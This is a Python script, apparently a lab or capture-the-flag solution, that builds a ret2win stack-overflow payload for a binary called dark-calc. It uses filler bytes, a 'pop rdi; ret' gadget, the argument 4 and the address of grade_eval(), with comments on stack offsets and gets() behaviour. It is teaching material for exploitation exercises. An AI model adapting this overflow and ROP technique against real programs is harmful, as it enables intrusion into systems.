#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc (ret2win with argument).

Stack frame of input():

    rbp-0x10   expression[16]
    rbp+0x00   saved rbp          <- offset 16
    rbp+0x08   saved return addr  <- offset 24

The binary is non-PIE, so every address below is a fixed constant.

grade_eval() only prints anything when its argument is 4:

    void grade_eval(int grade) {
        if (grade == 4) printf("\n Hope %c will be your grade! \n", ...);
    }

and `int grade` arrives in %edi.  So the chain is

    [24 filler] -> pop rdi; ret -> 4 -> grade_eval
"""
import struct
import sys

FILLER = 24        # expression[16] + saved rbp
POP_RDI_RET = 0x401C93   # __libc_csu_init+99
GRADE_EVAL = 0x401A87


def qword(value):
    return struct.pack("<Q", value)


# The last byte of GRADE_EVAL is 0x00 anyway (0x0000000000401a87), so we send
# the address minus its top byte and let the NUL that gets() appends complete
# it.  That keeps the whole payload at 47 bytes instead of 48, which matters on
# hosts whose stack top happens to sit right behind the saved return address.
payload = (
    b"A" * FILLER
    + qword(POP_RDI_RET)
    + qword(4)
    + qword(GRADE_EVAL)[:7]
    + b"\n"
)

sys.stdout.buffer.write(payload)
